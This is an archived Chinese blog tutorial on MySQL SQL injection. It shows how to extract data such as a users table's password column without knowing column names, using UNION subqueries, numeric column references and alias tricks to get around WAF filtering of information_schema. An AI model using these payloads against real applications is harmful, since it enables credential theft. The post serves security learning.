---
title: 不知道列名的情况下注入
author: Ridter
blog_name: Evi1cg's blog
blog_url: https://evi1cg.me/
source_url: https://evi1cg.me/archives/sqli_without_knowing_columns_names.html
published_at: '2019-02-13'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- Sqli
summary: 此博客主要用来记录自己技术生涯中所学的一些知识,用来分享和备忘。
license: 版权归原作者所有
content_hash: sha256:df0b897db46499e7f25c8a3ccaf2ff9590c302d96e04f22ca22d9ed3c641e842
---

> **原文标题**：不知道列名的情况下注入
> **作者 / 博客**：Ridter（[Evi1cg's blog](https://evi1cg.me/)）
> **原文链接**：<https://evi1cg.me/archives/sqli_without_knowing_columns_names.html>
> **发布日期**：2019-02-13 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![-w1225](./images/01.webp)

## 0x00 简介

在 mysql => 5 的版本中存在库`information_schema`,记录着mysql中所有表的结构，通常，在mysql sqli中，我们会通过此库中的表去获取其他表的结构，即表名，列名等。但是这个库也会经常被WAF过滤。当我们通过暴力破解获取到表名后，该如何进行下一步利用呢？

> 在information_schema中，除了SCHEMATA，TABLES，COLUMNS有表信息外，高版本的mysql中，还有INNODB_TABLES及INNODB_COLUMNS中记录着表结构。

## 0x01 不使用表名查询

正常的查询如下：

![-w489](./images/02.webp)

其中，列名为`id`,`name`,`pass`,`mail`,`phone`，使用union查询

```crystal
select 1,2,3,4,5 union select * from users;
```

![-w502](./images/03.webp)

接着，就可以继续使用数字来对应列,如3对应了表里面的pass:

```crystal
select `3` from (select 1,2,3,4,5 union select * from users)a;
```

![-w640](./images/04.webp)

当 ` 不能使用的时候，使用别名来代替：

```crystal
select b from (select 1,2,3 as b,4,5 union select * from users)a;
```

![-w713](./images/05.webp)

在注入中查询多个列：

```crystal
select concat(`2`,0x3a,`3`) from (select 1,2,3,4,5 union select * from users)a limit 1,1;
```

![-w808](./images/06.webp)

FROM:[Extracting data without knowing columns names](https://blog.redforce.io/sqli-extracting-data-without-knowing-columns-names/)
